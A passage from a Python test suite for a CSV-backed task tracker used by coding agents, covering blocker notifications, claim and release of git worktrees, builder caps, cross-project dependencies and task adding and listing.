        self.assertEqual((self.rows()["T-101"]["Status"], self.rows()["T-101"]["Blocker"]), ("Blocked", "needs founder: need the DNS login; add it to the vault"))
        again = self.tracker("block", "T-101", "need the DNS login; add it to the vault", "--needs", "founder", "--class", "access", "--default", "keep the old record", "--why", "access", cwd=wt)
        self.assertEqual(again.returncode, 0, again.stderr)
        self.assertEqual(self.log("notify.log"), "")

    def test_10b_founder_block_sends_the_text_when_no_card_would_come(self):
        """T-177 review: no bridge on this machine, a stopped one, or one that does not read this project makes no card, so the text goes out."""
        args = ("need the DNS login; add it to the vault", "--needs", "founder", "--class", "access", "--default", "keep the old record", "--why", "access")
        for i, feed in enumerate((None, {"age": 7200}, {"projects": ["other"]}, {"raw": "{"}, {"raw": "[]"}), 1):
            with self.subTest(feed=feed):
                self.put([row("T-101", "Alpha")])
                self.feed(**feed) if feed else os.path.exists(self.feed_path) and os.remove(self.feed_path)
                r = self.tracker("block", "T-101", *args)
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertIn("blocked T-101, notified", r.stdout)
                self.assertEqual(self.log("notify.log").count("BLOCKED proj-a T-101"), i)

    def test_10d_founder_block_checks_bot_alive_heartbeat(self):
        """T-206: a stale bot-alive (>15 min) sends the text even with a fresh feed; a missing or fresh one counts as alive."""
        alive_path = os.path.join(os.path.dirname(self.feed_path), "bot-alive")
        cases = (
            (None, False, False),   # missing -> alive (FounderOS jobs bot does not write it yet)
            (60, False, False),     # fresh -> alive
            (960, False, True),     # stale (16 min) without clock -> text sent
            (960, True, True),      # stale (16 min) with clock -> text sent
            (60, True, False),      # fresh with clock -> no text sent
        )
        sent = 0
        for age, clock, texted in cases:
            with self.subTest(age=age, clock=clock):
                self.put([row("T-101", "Alpha")])
                self.feed()
                if age is None:
                    if os.path.exists(alive_path):
                        os.remove(alive_path)
                else:
                    writef(alive_path, "")
                    t = time.time() - age
                    os.utime(alive_path, (t, t))
                args = ("May we sort the list by date?", "--needs", "founder", "--class", "personal", "--default", "keep the old order",
                        *(("--reversible",) if clock else ("--why", "personal")))
                r = self.tracker("block", "T-101", *args)
                self.assertEqual(r.returncode, 0, r.stderr)
                if texted:
                    sent += 1
                    self.assertIn("blocked T-101, notified", r.stdout)
                else:
                    self.assertIn("no text sent", r.stdout)
                self.assertEqual(self.log("notify.log").count("BLOCKED proj-a T-101"), sent)

    def test_10c_an_ask_with_a_clock_is_texted_while_every_card_slot_is_taken(self):
        """T-177 review, 2026-12-19: 5 cards open and 21 in the feed, so a new card waits unseen while its 72h default runs out."""
        args = ("May we sort the list by date?", "--needs", "founder", "--class", "personal", "--default", "keep the old order")
        for n, clock, texted in ((5, True, True), (4, True, False), (5, False, False)):
            with self.subTest(open=n, clock=clock):
                self.put([row("T-101", "Alpha")])
                with open(os.path.join(os.path.dirname(self.feed_path), "cards.json"), "w") as fh:
                    json.dump({str(i): {"status": "open" if i < n else "closed"} for i in range(9)}, fh)
                r = self.tracker("block", "T-101", *args, *(("--reversible",) if clock else ("--why", "personal")))
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertIn("blocked T-101, notified" if texted else "no text sent", r.stdout)

    def test_10a_stakeholder_block_notifies_once_and_failed_notify_is_loud(self):
        self.put([row("T-101", "Alpha"), row("T-102", "Beta")])
        self.assertEqual(self.tracker("claim", "T-101").returncode, 0)
        wt = os.path.join(self.clones["a"], ".claude", "worktrees", "feat-t101-alpha")
        args = ("--needs", "stakeholder", "--default", "keep the old record")
        r = self.tracker("block", "T-101", "need the DNS login; add it to the vault", *args, cwd=wt)
        self.assertEqual(r.returncode, 0, r.stderr)
        msg = self.log("notify.log")
        for needle in ("proj-a", "T-101", "Alpha", "laptop", "runA", "feat/t101-alpha", "need the DNS login; add it to the vault"):
            self.assertIn(needle, msg)
        self.assertEqual(msg.count("need the DNS login; add it to the vault"), 1)  # the text is printed once, not as blocker and action
        self.assertEqual(self.rows()["T-101"]["Blocker"], "needs stakeholder: need the DNS login; add it to the vault")
        again = self.tracker("block", "T-101", "need the DNS login; add it to the vault", *args, cwd=wt)
        self.assertEqual(again.returncode, 0)
        self.assertIn("already sent", again.stdout)
        self.assertEqual(self.log("notify.log").count("---"), 1)
        # a failed notify: non-zero, the row stays written, and the same command sends again once notify works
        self.assertEqual(self.tracker("claim", "T-102").returncode, 0)
        wt2 = os.path.join(self.clones["a"], ".claude", "worktrees", "feat-t102-beta")
        writef(os.path.join(self.fake, "notify.fail"), "")
        bad = self.tracker("block", "T-102", "need access", "--needs", "stakeholder", "--default", "ship without it", cwd=wt2)
        self.assertEqual(bad.returncode, 0, bad.stderr)  # the row is written: a failed send is a warning, not an error
        self.assertIn("not notified", bad.stderr)
        self.assertEqual(self.rows()["T-102"]["Status"], "Blocked")
        os.remove(os.path.join(self.fake, "notify.fail"))
        self.assertEqual(self.tracker("block", "T-102", "need access", "--needs", "stakeholder", "--default", "ship without it", cwd=wt2).returncode, 0)
        self.assertEqual(self.log("notify.log").count("---"), 2)

    def test_10b_missing_notify_binary_falls_back_to_ssh_and_a_dead_ssh_still_exits_0(self):
        self.conf_extra = "NOTIFY_CMD=claude-notify-not-installed\n"  # a later key wins over the one write_conf puts first
        self.write_conf()
        fake_ssh = '#!/usr/bin/env bash\n[ -f "$FAKE_GH_DIR/ssh.fail" ] && { echo "ssh: no route" >&2; exit 255; }\necho "ARGS: $*" >> "$FAKE_GH_DIR/ssh.log"; cat >> "$FAKE_GH_DIR/ssh.log"; echo "---" >> "$FAKE_GH_DIR/ssh.log"; echo sent\n'
        writef(os.path.join(self.bin, "ssh"), fake_ssh)
        os.chmod(os.path.join(self.bin, "ssh"), 0o755)
        self.put([row("T-101", "Alpha"), row("T-102", "Beta")])
        args = ("--needs", "stakeholder", "--default", "keep the old record")
        self.assertEqual(self.tracker("claim", "T-101").returncode, 0)
        wt = os.path.join(self.clones["a"], ".claude", "worktrees", "feat-t101-alpha")
        r = self.tracker("block", "T-101", "need the DNS login", *args, cwd=wt)
        self.assertEqual(r.returncode, 0, r.stderr)
        sent = self.log("ssh.log")
        self.assertRegex(sent.splitlines()[0], r"^ARGS: .*founderos-vps claude-notify --kind alert --no-filter$")
        self.assertIn("need the DNS login", sent)  # the message travels on stdin, never in the command line
        self.assertNotIn("need the DNS login", sent.splitlines()[0])
        # ssh dead too: row written, reason on stderr, exit 0, and the same command sends again once ssh works
        self.assertEqual(self.tracker("claim", "T-102").returncode, 0)
        wt2 = os.path.join(self.clones["a"], ".claude", "worktrees", "feat-t102-beta")
        writef(os.path.join(self.fake, "ssh.fail"), "")
        bad = self.tracker("block", "T-102", "need access", "--needs", "stakeholder", "--default", "ship without it", cwd=wt2)
        self.assertEqual(bad.returncode, 0, bad.stderr)
        self.assertIn("not notified:", bad.stderr)
        self.assertIn("no route", bad.stderr)
        self.assertEqual(self.rows()["T-102"]["Status"], "Blocked")
        os.remove(os.path.join(self.fake, "ssh.fail"))
        self.assertEqual(self.tracker("block", "T-102", "need access", "--needs", "stakeholder", "--default", "ship without it", cwd=wt2).returncode, 0)
        self.assertEqual(self.log("ssh.log").count("---"), 2)

    def test_11_row_filter_block_re_and_deps(self):
        self.conf_extra = "ROW_FILTER=owner=eng\nBLOCK_COL='Open Qs'\nBLOCK_RE='Q-[A-Za-z0-9]+'\n"
        self.write_conf()
        self.put([row("T-201", "Free", Milestone="M2"), row("T-202", "Not ours", Owner="Design"), row("T-203", "Asks", **{"Open Qs": "see Q-7"}),
                  row("T-204", "Needs 201", **{"Depends on": "T-201"}), row("T-205", "Dep done", **{"Depends on": "T-206"}),
                  row("T-206", "Finished", status="Done (PR #3)"), row("T-207", "Legacy", status="In progress, someone", Updated=ago(1), Holder="h")])
        out = self.tracker("next").stdout.splitlines()
        self.assertEqual(out[0], "NEXT NEW T-205")  # M1 sorts before M2
        self.assertEqual([l for l in out if l.startswith("NEW")], ["NEW T-205 | Dep done", "NEW T-201 | Free"])
        self.assertIn("NOT READY T-203 | blocked by Q-7", out)
        self.assertIn("NOT READY T-204 | deps not done: T-201", out)
        self.assertFalse([l for l in out if "T-202" in l])
        self.assertTrue([l for l in out if l.startswith("HELD T-207")])
        self.assertEqual(self.tracker("claim", "T-202").returncode, 2)
        self.assertEqual(self.tracker("claim", "T-203").returncode, 2)
        js = json.loads(self.tracker("next", "--json").stdout)
        self.assertEqual(js["next"], {"kind": "NEW", "task": "T-205", "type": "unset"})

    def test_12_missing_columns_refuse_then_migrate(self):
        legacy = [h for h in HEADER if h not in ("Holder", "Environment", "Run", "Branch", "PR", "Blocker", "Next step", "Updated")]
        writef(os.path.join(self.fake, "tracker.csv"), render([row("T-101", "Alpha, beta")], header=legacy))
        r = self.tracker("claim", "T-101")
        self.assertEqual(r.returncode, 2)
        self.assertIn("tracker migrate", r.stderr)
        self.assertEqual(self.tracker("migrate").returncode, 0)
        text = readf(os.path.join(self.fake, "tracker.csv"))
        self.assertEqual(text.splitlines()[0], ",".join(legacy + ["Holder", "Environment", "Run", "Branch", "PR", "Blocker", "Next step", "Updated"]))
        self.assertIn('"Alpha, beta"', text)
        self.assertIn("nothing to migrate", self.tracker("migrate").stdout)
        self.assertEqual(self.tracker("claim", "T-101").returncode, 0)

    def test_13_check_without_claim_file_is_silent_and_offline(self):
        r = self.tracker("check", cwd=self.clones["a"])
        self.assertEqual((r.returncode, r.stdout, r.stderr), (0, "", ""))
        self.assertEqual(self.log("gh.log"), "")

    def test_14b_run_id_falls_back_to_claude_code_session_id(self):
        self.put([row("T-101")])
        e = {k: v for k, v in self.env.items() if k != "TRACKER_RUN"}
        e.update(TRACKER_ENV="laptop", CLAUDE_CODE_SESSION_ID="abc")
        conf = os.path.join(self.d, "conf", "proj-a.conf")
        r = subprocess.run([sys.executable, TRACKER, "claim", "T-101", "--conf", conf], cwd=os.path.join(self.d, "cwd"), env=e,
                           capture_output=True, text=True)
        self.assertEqual(r.returncode, 0, r.stderr)
        got = self.rows()["T-101"]
        self.assertEqual(got["Run"], "abc")
        self.assertRegex(got["Holder"], r"^laptop:abc:[0-9a-f]{6}$")

    def test_14_conf_found_by_origin_when_no_project_given(self):
        self.put([row("T-101")])
        e = {**self.env, "TRACKER_ENV": "laptop", "TRACKER_RUN": "runA"}
        os.remove(os.path.join(self.d, "conf", "proj-b.conf"))  # two confs for one repo would be ambiguous
        r = subprocess.run([sys.executable, TRACKER, "next"], cwd=self.clones["a"], env=e, capture_output=True, text=True)
        self.assertEqual(r.stdout.splitlines()[0], "NEXT NEW T-101", r.stderr)

    def kept_release(self, subject="chore(claim): reserve", change=False, wip_change=False, lock=False, merging=False, conflict=False, rc=0):
        """Release a PR leftover whose worktree sits one commit past origin (claim-branch took the claim commit back there)
        and whose branch has a fresh WIP snapshot. Returns (worktree, origin tip)."""
        self.branch_on_remote("feat/t101-thing", 9)
        self.put([row("T-101", status="Building", Holder="x:y:z", Branch="feat/t101-thing", Updated=ago(9))])
        r = self.tracker("claim", "T-101")
        self.assertEqual(r.returncode, 0, r.stderr)
        wt = re.search(r"worktree=(\S+)", r.stdout).group(1)
        tip = sh("git", "rev-parse", "HEAD", cwd=wt)
        if change:
            writef(os.path.join(wt, "work.txt"), "real")
            sh("git", "add", "work.txt", cwd=wt)
        sh("git", "commit", "-q", "--allow-empty", "-m", subject, cwd=wt)
        tree = sh("git", "rev-parse", "HEAD^{tree}", cwd=wt)
        if wip_change:
            blob = sh("git", "hash-object", "-w", os.path.join(wt, ".git"), cwd=wt)
            tree = subprocess.run(["git", "mktree"], input=f"100644 blob {blob}\tunsaved.txt\n", cwd=wt, capture_output=True,
                                  text=True, check=True).stdout.strip()
        snap = sh("git", "commit-tree", tree, "-p", "HEAD", "-m", "wip: x", cwd=wt)
        sh("git", "push", "-q", "origin", f"{snap}:refs/wip/feat/t101-thing", cwd=wt)
        writef(os.path.join(self.fake, "keep"), "")
        if merging:   # stopped in the middle of a merge, as a conflict leaves it
            other = sh("git", "commit-tree", "HEAD^{tree}", "-p", "HEAD^", "-m", "other", cwd=wt)
            sh("git", "merge", "-q", "--no-commit", "--no-ff", other, cwd=wt)
        if conflict:   # unmerged files with no MERGE_HEAD, as wip-save's cherry-pick --no-commit or a stash pop leaves them
            blob = sh("git", "rev-parse", "HEAD:f.txt", cwd=wt)
            info = f"0 {'0' * 40}\tf.txt\n" + "".join(f"100644 {blob} {n}\tf.txt\n" for n in (1, 2, 3))
            subprocess.run(["git", "update-index", "--index-info"], input=info, cwd=wt, text=True, check=True)
        if lock:
            writef(os.path.join(sh("git", "rev-parse", "--absolute-git-dir", cwd=wt), "index.lock"), "")
        r = self.released = self.tracker("release", "T-101", cwd=wt)
        self.assertEqual(r.returncode, rc, r.stderr)
        return wt, tip

    def wip_ref(self):
        return sh("git", "for-each-ref", "--format=%(refname)", "refs/wip", cwd=self.origin)

    def test_201_kept_release_frees_the_worktree_and_the_wip_snapshot(self):
        # 2026-12-18 T-177: after the claim commit was taken back on GitHub, the worktree still had it: worktree-holds read
        # "unpushed work" (72h) and the snapshot read "still working" (2h), so the released row could not be claimed
        wt, tip = self.kept_release()
        self.assertEqual(sh("git", "rev-parse", "HEAD", cwd=wt), tip)
        self.assertEqual(self.wip_ref(), "")
        self.assertIn("NEXT LEFTOVER T-101", self.tracker("next").stdout)

    def test_201d_the_worktree_is_freed_while_the_row_is_still_held(self):
        # review of #168: cleaning up after the row was given up let the next holder claim the same worktree meanwhile
        real = subprocess.run(["which", "git"], capture_output=True, text=True, check=True).stdout.strip()
        wrap = os.path.join(self.bin, "git")
        writef(wrap, f'''#!/usr/bin/env bash
case "$*" in *" reset -q --keep "*) cp "$FAKE_GH_DIR/tracker.csv" "$FAKE_GH_DIR/at-reset.csv" ;; esac
exec {real} "$@"
''')
        os.chmod(wrap, 0o755)
        self.kept_release()
        at = next(csv.DictReader(io.StringIO(readf(os.path.join(self.fake, "at-reset.csv")), newline="")))
        self.assertNotEqual(at["Holder"], "")
        self.assertEqual(self.rows()["T-101"]["Holder"], "")

    def test_201f_a_failed_fetch_keeps_the_row_held_so_release_can_run_again(self):
        # review of #168: freed with the claim commit still in the worktree, the row read as unpushed work for 72h
        self.put([row("T-101", "Alpha")])
        self.assertEqual(self.tracker("claim", "T-101").returncode, 0)
        wt = os.path.join(self.clones["a"], ".claude", "worktrees", "feat-t101-alpha")
        writef(os.path.join(self.fake, "keep"), "")
        os.rename(self.origin, self.origin + ".off")
        r = self.tracker("release", "T-101", cwd=wt)
        self.assertEqual(r.returncode, 2, r.stderr)
        self.assertNotEqual(self.rows()["T-101"]["Holder"], "")
        os.rename(self.origin + ".off", self.origin)
        r = self.tracker("release", "T-101", cwd=wt)
        self.assertEqual((r.returncode, self.rows()["T-101"]["Holder"]), (0, ""), r.stderr)

    def test_201g_a_failed_reset_keeps_the_row_held_so_release_can_run_again(self):
        wt, tip = self.kept_release(lock=True, rc=2)
        self.assertNotEqual(self.rows()["T-101"]["Holder"], "")
        os.remove(os.path.join(sh("git", "rev-parse", "--absolute-git-dir", cwd=wt), "index.lock"))
        r = self.tracker("release", "T-101", cwd=wt)
        self.assertEqual((r.returncode, self.rows()["T-101"]["Holder"]), (0, ""), r.stderr)
        self.assertEqual(sh("git", "rev-parse", "HEAD", cwd=wt), tip)

    def test_201h_a_failed_snapshot_delete_keeps_the_row_held(self):
        hook = os.path.join(self.origin, "hooks", "pre-receive")
        os.makedirs(os.path.dirname(hook), exist_ok=True)
        writef(hook, '#!/bin/sh\nread old new ref; case "$new" in *[!0]*) exit 0 ;; esac; exit 1\n')
        os.chmod(hook, 0o755)
        wt, _ = self.kept_release(rc=2)
        self.assertNotEqual(self.rows()["T-101"]["Holder"], "")
        os.remove(hook)
        r = self.tracker("release", "T-101", cwd=wt)
        self.assertEqual((r.returncode, self.rows()["T-101"]["Holder"], self.wip_ref()), (0, "", ""), r.stderr)

    def test_201i_a_release_in_the_middle_of_a_merge_goes_through(self):
        # git refuses reset --keep during a merge, so "run release again" could never work; the merge is left as it is
        wt, _ = self.kept_release(merging=True)
        self.assertEqual(self.rows()["T-101"]["Holder"], "")
        self.assertTrue(sh("git", "rev-parse", "--verify", "MERGE_HEAD", cwd=wt))

    def test_201j_a_release_with_unresolved_conflicts_goes_through(self):
        wt, _ = self.kept_release(conflict=True)
        self.assertEqual(self.rows()["T-101"]["Holder"], "")
        self.assertTrue(sh("git", "ls-files", "-u", cwd=wt))

    def test_201k_release_names_its_own_claim_commit(self):
        self.kept_release()
        self.assertIn("--release acme/app feat/t101-thing " + "2" * 40, self.log("cb.log"))

    def test_201e_release_passes_on_what_claim_branch_could_not_do(self):
        self.kept_release()
        self.assertIn("could not take back X", self.released.stderr)

    def test_201b_kept_release_keeps_unpushed_work(self):
        wt, tip = self.kept_release(subject="feat: work", change=True)
        self.assertNotEqual(sh("git", "rev-parse", "HEAD", cwd=wt), tip)
        self.assertEqual(readf(os.path.join(wt, "work.txt")), "real")
        self.assertEqual(self.wip_ref(), "refs/wip/feat/t101-thing")

    def test_201c_kept_release_keeps_a_snapshot_with_unsaved_files(self):
        wt, tip = self.kept_release(wip_change=True)
        self.assertEqual(sh("git", "rev-parse", "HEAD", cwd=wt), tip)
        self.assertEqual(self.wip_ref(), "refs/wip/feat/t101-thing")

    def test_15_release_gives_row_back_or_keeps_leftover(self):
        self.put([row("T-101", "Alpha"), row("T-102", "Beta")])
        self.tracker("claim", "T-101")
        self.tracker("claim", "T-102")
        wt1 = os.path.join(self.clones["a"], ".claude", "worktrees", "feat-t101-alpha")
        wt2 = os.path.join(self.clones["a"], ".claude", "worktrees", "feat-t102-beta")
        self.assertEqual(self.tracker("release", "T-101", cwd=wt1).returncode, 0)
        got = self.rows()["T-101"]
        self.assertEqual((got["Status"], got["Holder"], got["Branch"], got["Updated"]), ("Not started", "", "", ""))
        self.assertFalse(os.path.exists(os.path.join(sh("git", "rev-parse", "--absolute-git-dir", cwd=wt1), "tracker-claim")))
        writef(os.path.join(self.fake, "keep"), "")  # claim-branch says the branch carries work
        self.assertEqual(self.tracker("release", "T-102", cwd=wt2).returncode, 0)
        got = self.rows()["T-102"]
        self.assertEqual((got["Status"], got["Holder"], got["Branch"], got["Updated"]), ("Building", "", "feat/t102-beta", ""))
        self.assertIn("LEFTOVER T-102", self.tracker("next", who="B").stdout)

    def held_rows(self, n):
        return [row(f"T-{200 + i}", status="Building", Holder="x:y:z", Branch=f"feat/t{200 + i}-held", Updated=ago(1)) for i in range(n)]

    def test_16_builder_cap_refuses_new_claim_with_exit_6(self):
        # 2026-10: up to five builders on one project, the memory reaper killed live eslint/tsc/vitest jobs 6-27 times a day
        self.conf_extra = "MAX_BUILDERS=2\n"
        self.write_conf()
        self.put(self.held_rows(2) + [row("T-101", "Fresh")])
        r = self.tracker("claim", "T-101")
        self.assertEqual(r.returncode, 6, r.stderr)
        self.assertIn("T-200", r.stderr)
        self.assertIn("T-201", r.stderr)
        self.assertEqual(self.log("cb.log"), "")
        self.put(self.held_rows(1) + [row("T-101", "Fresh")])  # one below the cap: allowed
        self.assertEqual(self.tracker("claim", "T-101").returncode, 0)

    def test_16b_default_cap_is_three(self):
        self.put(self.held_rows(3) + [row("T-101", "Fresh")])
        self.assertEqual(self.tracker("claim", "T-101").returncode, 6)

    def test_16c_leftover_is_claimable_at_cap(self):
        self.conf_extra = "MAX_BUILDERS=1\n"
        self.write_conf()
        self.branch_on_remote("feat/t101-thing", 9)
        self.put(self.held_rows(1) + [row("T-101", status="Building", Holder="x:y:z", Branch="feat/t101-thing", Updated=ago(9))])
        r = self.tracker("claim", "T-101")
        self.assertEqual(r.returncode, 0, r.stderr)

    def test_16d_zero_means_no_cap(self):
        self.conf_extra = "MAX_BUILDERS=0\n"
        self.write_conf()
        self.put(self.held_rows(6) + [row("T-101", "Fresh")])
        self.assertEqual(self.tracker("claim", "T-101").returncode, 0)

    def test_16e_next_at_cap_offers_no_new_task_but_still_offers_leftover(self):
        self.conf_extra = "MAX_BUILDERS=2\n"
        self.write_conf()
        self.put(self.held_rows(2) + [row("T-101", "Fresh")])
        r = self.tracker("next")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(r.stdout.splitlines()[0], "NEXT NONE")
        self.assertIn("AT CAP 2 of 2 builders: T-200, T-201", r.stdout)
        js = json.loads(self.tracker("next", "--json").stdout)
        self.assertEqual(js["next"], {"kind": "NONE", "reason": "builder cap", "cap": 2, "held": ["T-200", "T-201"]})
        self.branch_on_remote("feat/t102-old", 9)
        self.put(self.held_rows(2) + [row("T-101", "Fresh"), row("T-102", status="Building", Holder="x:y:z", Branch="feat/t102-old", Updated=ago(9))])
        self.assertEqual(self.tracker("next").stdout.splitlines()[0], "NEXT LEFTOVER T-102")

    def test_17_closes_clears_next_step_and_blocker(self):
        # a Done row kept the "Left: ..." text of an earlier Part-of PR and still read like work was left
        writef(os.path.join(self.fake, "prs.json"), json.dumps([{"number": 12, "headRefName": "feat/t101-thing", "mergedAt": "2026-10-30T10:15:42Z",
                                                                  "body": "Closes T-101\n"}]))
        self.put([row("T-101", status="Building", Holder="x:y:z", Branch="feat/t101-thing", Updated=ago(1), PR="#5",
                      **{"Next step": "SV1-SV4", "Blocker": "waiting on X"})])
        self.assertEqual(self.tracker("sync").returncode, 0)
        got = self.rows()["T-101"]
        self.assertEqual((got["Status"], got["PR"], got["Next step"], got["Blocker"]), ("Done", "#12", "", ""))


class Dependencies(Sandbox):
    """What keeps a Not started row out of `next`: a dependency in this file, a `<project>:<id>` row of another project's tracker
    (2026-11-27: replaces the GitHub-issue blockers of ISSUE_IMPORT), or a BLOCK_COL match."""

    def other(self, rows):
        writef(os.path.join(self.d, "conf", "other.conf"), "TRACKER_REPO=acme/tracker\nTRACKER_PATH=other.csv\nCODE_REPO=acme/api\nWORK_BASE=main\n")
        writef(os.path.join(self.fake, "other.csv"), render(rows))

    def test_25_block_col_match_is_not_pickable_and_says_why(self):
        self.conf_extra = "ID_RE='#\\d+'\nBLOCK_COL='Blocked by'\nBLOCK_RE='\\S.*'\n"
        self.write_conf()
        self.put([row("#7", "Waits on api", **{"Blocked by": "acme/api#245"}), row("#8", "Free")], header=HEADER + ["Blocked by"])
        out = self.tracker("next").stdout.splitlines()
        self.assertEqual(out[0], "NEXT NEW #8")
        self.assertIn("NOT READY #7 | blocked by acme/api#245", out)
        self.assertEqual(self.tracker("claim", "#7").returncode, 2)

    def test_26_other_project_dep_waits_until_that_row_is_done(self):
        self.other([row("T-344", status="In review")])
        self.put([row("T-5", "Needs the api", **{"Depends on": "other:T-344"}), row("T-344", status="Done")])  # a local T-344 is not the other one
        out = self.tracker("next").stdout.splitlines()
        self.assertIn("NOT READY T-5 | deps not done: other:T-344", out)
        self.other([row("T-344", status="Done")])
        self.assertEqual(self.tracker("next").stdout.splitlines()[0], "NEXT NEW T-5")

    def test_26b_stale_row_with_an_open_dep_waits_instead_of_jumping_the_queue(self):
        # 2026-12-07: T-2's last step lived in another project's Blocked rows; as a leftover it came first on every `next`,
        # each session claimed it, found nothing to build, released it, and it was offered again
        self.other([row("T-4", status="Blocked")])
        self.put([row("T-2", status="Building", Branch="feat/t2-thing", PR="#60", Updated=ago(9), **{"Depends on": "other:T-4"}),
                  row("T-3", "Free")])
        out = self.tracker("next").stdout.splitlines()
        self.assertEqual(out[0], "NEXT NEW T-3")
        self.assertIn("NOT READY T-2 | deps not done: other:T-4", out)
        c = self.tracker("claim", "T-3")
        self.assertEqual(c.returncode, 0, c.stderr)  # not "leftover first: T-2"
        r = self.tracker("claim", "T-2", who="B")
        self.assertEqual(r.returncode, 2, r.stderr)
        self.assertIn("not ready: deps not done: other:T-4", r.stderr)
        self.other([row("T-4", status="Done")])
        self.assertIn("LEFTOVER T-2", self.tracker("next", who="B").stdout)

    def test_26c_a_merged_dep_waiting_on_its_prod_check_is_met(self):
        # 2026-12-21 (T-246): oplify-admin T-15..T-21 sat NOT READY behind T-14, merged and Waiting on a staging check
        # that needs the founder's deploy secrets; merged code is enough to build on
        vn = "verify after deploy: from 2026-12-21: open an org page"
        self.other([row("T-9", status="Waiting", PR="#4", **{"Next step": vn})])
        self.put([row("T-14", status="Waiting", PR="#41", **{"Next step": vn}), row("T-15", **{"Depends on": "T-14, other:T-9"}),
                  row("T-16", status="Waiting", **{"Next step": "until 2026-12-28"}), row("T-17", **{"Depends on": "T-16"})])
        out = self.tracker("next").stdout.splitlines()
        self.assertTrue([l for l in out if l.startswith("NEW T-15")], out)
        self.assertIn("NOT READY T-17 | deps not done: T-16", out)  # Waiting without a verify step still holds

    def test_27_local_and_other_project_deps_mix(self):
        self.other([row("T-9", status="Done")])
        self.put([row("T-1"), row("T-5", **{"Depends on": "T-1, other:T-9"})])
        self.assertIn("NOT READY T-5 | deps not done: T-1", self.tracker("next").stdout.splitlines())

    def test_28_unreadable_dep_project_fails_closed(self):
        self.put([row("T-5", **{"Depends on": "nosuch:T-1"}), row("T-6")])
        r = self.tracker("next")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(r.stdout.splitlines()[0], "NEXT NEW T-6")
        self.assertIn("NOT READY T-5 | deps not done: nosuch:T-1", r.stdout.splitlines())
        self.assertIn("dependency project nosuch unreadable", r.stderr)

    def test_29_a_conf_still_on_issue_import_is_refused(self):
        self.conf_extra = "ISSUE_IMPORT=1\n"
        self.write_conf()
        r = self.tracker("next")
        self.assertEqual(r.returncode, 2)
        self.assertIn("ISSUE_IMPORT was removed", r.stderr)


class AddTask(Sandbox):
    """`tracker add`: a CSV row through the same compare-and-swap write."""
    NOTES = HEADER + ["Notes"]
    LINK = "https://github.com/acme/tracker/blob/main/backlog.csv"

    def csv_bytes(self):
        return readf(os.path.join(self.fake, "tracker.csv"), "rb")

    def created(self):
        p = os.path.join(self.fake, "created.json")
        return [json.loads(l) for l in readf(p).splitlines()] if os.path.exists(p) else []

    def test_30_adds_next_id_not_started_notes_and_sorts_after_the_planned_work(self):
        self.put([row("T-101", "First", Milestone="M1"), row("T-102", "Later", Milestone="M3"), row("T-110", "Finished", status="Done", Milestone="M2")],
                 header=self.NOTES + ["Type", "Priority"])  # a file that already has the Type and Priority columns keeps every other byte
        before = self.csv_bytes()
        r = self.tracker("add", "--type", "chore", "  A new   idea ", "--notes", "line one, with comma\nline \"two\"")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(r.stdout.splitlines(), ["added T-111: A new idea", self.LINK])
        new = self.rows()["T-111"]
        self.assertEqual((new["Title"], new["Status"], new["Notes"], new["Holder"], new["Milestone"]),
                         ("A new idea", "Not started", 'line one, with comma\nline "two"', "", "M3"))
        self.assertEqual(self.log("gh.log").count("-X PUT"), 1)
        self.assertTrue(self.csv_bytes().startswith(before))  # every other row is untouched
        nxt = self.tracker("next").stdout.splitlines()
        self.assertEqual(nxt[0], "NEXT NEW T-101")
        self.assertEqual([l for l in nxt if l.startswith("NEW")], ["NEW T-101 | First", "NEW T-102 | Later", "NEW T-111 | A new idea"])

    def test_30b_list_shows_every_row_and_open_hides_done(self):
        self.put([row("T-101", "First", Notes="why: it broke\nsecond line"), row("T-110", "Finished", status="Done")], header=self.NOTES)
        r = self.tracker("list")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(r.stdout.splitlines(), ["T-101 | P2 | Not started | unset | First | why: it broke second line", "T-110 | P2 | Done | unset | Finished", "2 rows"])
        self.assertEqual(self.tracker("list", "--open").stdout.splitlines(), ["T-101 | P2 | Not started | unset | First | why: it broke second line", "1 rows (open only)"])
        j = json.loads(self.tracker("list", "--json").stdout)
        self.assertEqual([(x["task"], x["status"], x["notes"]) for x in j], [("T-101", "Not started", "why: it broke\nsecond line"), ("T-110", "Done", "")])
        self.assertNotIn("-X PUT", self.log("gh.log"))  # a read: nothing written

    def test_30c_note_appends_a_dated_labelled_line_once(self):
        self.put([row("T-101", "First", Notes="why: it broke")], header=self.NOTES)
        r = self.tracker("note", "T-101", "07:10 IST · agent · sweep:   web-client dead at f.txt:1", "--label", "Evidence")
        self.assertEqual((r.returncode, r.stdout.strip()), (0, "noted T-101"), r.stderr)
        today = dt.datetime.now(dt.timezone.utc).strftime("%Y-%m-%d")
        self.assertEqual(self.rows()["T-101"]["Notes"], f"why: it broke\nEvidence {today}: 07:10 IST · agent · sweep: web-client dead at f.txt:1")
        self.assertEqual(self.tracker("note", "T-101", "07:10 IST · agent · sweep: web-client dead at f.txt:1", "--label", "Evidence").stdout.strip(),
                         "T-101 already has that note")
        self.assertEqual(self.tracker("note", "T-101", "plain").returncode, 0)
        self.assertTrue(self.rows()["T-101"]["Notes"].endswith(f"\nNote {today}: plain"))
        self.assertEqual(self.tracker("note", "T-999", "x").returncode, 2)

    def test_30d_projects_lists_confs_with_a_tracker(self):
        conf = os.path.join(self.d, "conf")
        writef(os.path.join(conf, "triage.conf"), "PROFILE=alt\nREPO=app\nGOAL=x\n")  # a routine with no tracker is not a project
        writef(os.path.join(conf, "zz-side.conf"), "TRACKER_REPO=acme/tracker\nTRACKER_PATH=side.csv\nCODE_REPO=acme/side\nWORK_BASE=beta\nPAUSED=1\n")
        r = self.tracker("projects")
        self.assertEqual(r.returncode, 0, r.stderr)
        lines = r.stdout.splitlines()
        self.assertIn("proj-a | acme/app | main | acme/tracker/backlog.csv", lines)
        self.assertIn("zz-side | acme/side | beta | acme/tracker/side.csv | paused", lines)
        self.assertFalse([x for x in lines if x.startswith("triage")])
        j = json.loads(self.tracker("projects", "--json").stdout)
        self.assertTrue({o["project"] for o in j} >= {"proj-a", "zz-side"})
        self.assertNotIn("contents", self.log("gh.log"))  # read from the confs alone: no GitHub call

    def test_31_id_keeps_the_files_own_format(self):
        self.put([row("T-007"), row("T-009", status="Done")])
